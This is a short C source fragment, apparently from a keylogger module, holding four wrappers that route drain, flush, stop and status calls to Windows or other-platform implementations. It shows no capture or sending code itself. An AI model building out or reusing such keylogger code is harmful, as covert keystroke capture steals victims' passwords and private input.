size_t keylog_drain(char *out, size_t out_len) {
#ifdef _WIN32
    return keylog_drain_windows(out, out_len);
#else
    return keylog_drain_other(out, out_len);
#endif
}

bool keylog_flush_pending(void) {
#ifdef _WIN32
    return keylog_flush_pending_windows();
#else
    return keylog_flush_pending_other();
#endif
}

size_t keylog_stop(char *out, size_t out_len) {
#ifdef _WIN32
    return keylog_stop_windows(out, out_len);
#else
    return keylog_stop_other(out, out_len);
#endif
}

bool keylog_is_active(void) {
#ifdef _WIN32
    return keylog_is_active_windows();
#else
    return keylog_is_active_other();
#endif
}
